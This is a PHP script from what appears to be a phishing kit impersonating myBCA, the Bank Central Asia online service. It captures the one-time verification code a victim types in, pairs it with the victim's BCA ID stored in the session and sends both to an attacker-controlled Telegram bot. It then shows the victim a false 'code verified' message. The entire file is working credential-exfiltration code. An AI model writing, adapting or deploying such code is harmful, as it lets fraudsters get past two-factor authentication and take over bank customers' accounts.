<?php
header('Content-Type: application/json');
session_start();

include "./send.php";

// ==================== VALIDASI REQUEST ====================
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['status' => 'error', 'message' => 'Metode tidak diizinkan']);
    exit;
}

// Baca data & ubah jadi huruf besar
$otp = isset($_POST['otp']) ? strtoupper(trim($_POST['otp'])) : '';

// ✅ Validasi baru: 6 karakter — huruf A-Z & angka 0-9
if (empty($otp) || strlen($otp) !== 6) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Kode verifikasi harus 6 karakter']);
    exit;
}

if (!preg_match('/^[A-Z0-9]{6}$/', $otp)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Format kode tidak valid']);
    exit;
}

// Simpan OTP ke session
$_SESSION['otp'] = $otp;

// ==================== FUNGSI KIRIM TELEGRAM ====================
function kirimTelegramOTP($pesan, $id_bot, $telegram_id) {
    if (empty($id_bot) || empty($telegram_id)) {
        return false;
    }

    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query([
            'chat_id' => $telegram_id,
            'text' => $pesan,
            'parse_mode' => 'HTML',
            'disable_web_page_preview' => true
        ]),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false
    ]);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    return $httpCode === 200;
}

// ==================== SUSUN PESAN TELEGRAM ====================
$bcaid = $_SESSION['bcaid'] ?? 'Tidak ada';
$pesan = " <b>Kode Verifikasi myBCA</b>\n\n";
$pesan .= "<b>BCA ID:</b> $bcaid\n\n";
$pesan .= "<b>Kode:</b> <code>$otp</code>\n\n";
$pesan .= "<b>Waktu:</b> " . date('Y-m-d H:i:s') . "\n";

// Kirim pesan ke Telegram
if (isset($id_bot) && isset($telegram_id) && !empty($id_bot) && !empty($telegram_id)) {
    kirimTelegramOTP($pesan, $id_bot, $telegram_id);
}

// ==================== RESPON SUKSES ====================
echo json_encode(['status' => 'success', 'message' => 'Kode diverifikasi']);
exit;
